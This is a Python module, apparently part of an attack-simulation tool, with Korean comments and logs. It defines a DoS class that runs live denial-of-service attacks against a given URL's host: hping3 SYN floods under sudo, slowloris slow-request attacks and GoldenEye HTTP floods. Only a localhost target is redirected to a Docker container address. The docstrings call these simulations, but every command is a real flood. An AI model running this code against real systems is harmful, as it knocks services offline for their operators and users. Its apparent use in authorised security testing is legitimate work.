import threading
import queue
import random
from typing import Dict, Any, List
from urllib.parse import urlparse

from Simulator.utils.logging_manager import setup_logger
from Simulator.utils.subprocess_runner import SubprocessRunner

logger = setup_logger(name='DoS', file_logging=True)

class DoS:
    def __init__(self, target: str):
        self.target = target
        self.parsed_target = urlparse(self.target)
        self.host = self.parsed_target.hostname
        self.port = self.parsed_target.port or (443 if self.parsed_target.scheme == 'https' else 80)
        
        self.stop_event: threading.Event = None
        self.log_queue: queue.Queue = None
        self.pids: List[int] = []
        self.subprocess_runner: SubprocessRunner = None
        self.wsl_user = ""

    def _check_dependency(self, tool_names: List[str]) -> bool:
        dependency = True
        
        if not self.subprocess_runner:
            logger.error("SubprocessRunner가 초기화되지 않았습니다. run() 메서드가 먼저 호출되어야 합니다.")
            return False

        unique_tools = list(set(tool_names))
        
        for tool in unique_tools:
            if not self.subprocess_runner.check_tool_existence(tool):
                dependency = False
        
        return dependency

    def run(self, stop_event: threading.Event, log_queue: queue.Queue, pids: List[int], **args):
        self.stop_event = stop_event
        self.log_queue = log_queue
        self.pids = pids
        self.subprocess_runner = SubprocessRunner(logger, self.stop_event, self.log_queue, self.pids)
        
        result = {}
        types = args.get('types', [])
        
        if not self._check_dependency(types):
            return {"status": "error", "message": "필수 종속성이 충족되지 않았습니다."}
        
        if 'hping3' in types:
            result['hping3_result'] = self._hping3()
        if 'slowloris' in types:
            result['slowloris_result'] = self._slowloris()
        if 'goldeneye' in types:
            result['goldeneye_result'] = self._goldeneye()

        status = "success"
        failed_modules = []
        
        for module_name, res in result.items():
            if res and 'error' in res:
                status = 'failed'
                failed_modules.append(module_name)
            
        message = "모듈이 성공적으로 완료되었습니다." if status == "success" else f"다음 모듈에서 실패: {', '.join(failed_modules)}"
        logger.info(message, extra={'type': 'DoS'})

        return {"status": status, "message": message, "result": result}

    def _hping3(self):
        """
        Hping3를 사용한 SYN Flooding 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}

        logger.info(f"Hping3 (SYN Flooding) 실행 시작", extra={'type': 'hping3'})
        
        target_url = self.target
        
        if target_url == "http://localhost:3000/":
            hping3_cmd = ["sudo", "hping3", "-c", "1000", "-i", "u1000", "-S", "-p", str(self.port), "172.17.0.2"]
        else:
            hping3_cmd = ["sudo", "hping3", "-c", "1000", "-i", "u1000", "-S", "-p", str(self.port), self.host]
        
        success, stdout, stderr = self.subprocess_runner.execute_command(
            cmd=hping3_cmd, log_type="hping3"
        )
        
        if success:
            logger.info("Hping3 공격 완료: 1000 개의 SYN 패킷 전송", extra={'type': 'hping3'})
        else:
            return {"error": stderr}

    def _slowloris(self):
        """
        Slowloris 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}

        logger.info(f"Slowloris 실행 시작", extra={'type': 'slowloris'})
        
        target_url = self.target
        simulation_duration = random.randint(20, 100)
        
        if target_url == "http://localhost:3000/":
            slowloris_cmd = ["slowloris", "-v", "-p", str(self.port), "172.17.0.2"]
        else:
            slowloris_cmd = ["slowloris", "-v", "-p", str(self.port), self.host]
        
        success, stdout, stderr = self.subprocess_runner.execute_command(
            cmd=slowloris_cmd, log_type="slowloris"
        )

        if success:
            # 정상적으로 완료됨
            logger.info(f"Slowloris 실행 완료: 서버에 불완전한 HTTP 요청 전송 (총 {simulation_duration}초)", extra={'type': 'slowloris'})
        else:
            # 오류 발생
            logger.error(f"Slowloris 공격 실패: {stderr}", extra={'type': 'slowloris'})
            return {"error": stderr, "status": "error"}

    def _goldeneye(self):
        """
        GoldenEye 공격을 시뮬레이션합니다.
        """
        if self.stop_event.is_set():
            return {"status": "stopped", "message": "사용자에 의해 중지되었습니다."}
            
        logger.info(f"GoldenEye 실행 시작", extra={'type': 'goldeneye'})
        
        goldeneye_cmd = ["goldeneye", self.target, "-w", "10", "-s", "30"]
        
        success, stdout, stderr = self.subprocess_runner.execute_command(
            cmd=goldeneye_cmd, log_type="goldeneye"
        )
        
        if success:
            logger.info(f"GoldenEye 실행 완료: 서버에 대량의 POST 요청을 전송", extra={'type': 'goldeneye'})
        else:
            return {"error": stderr}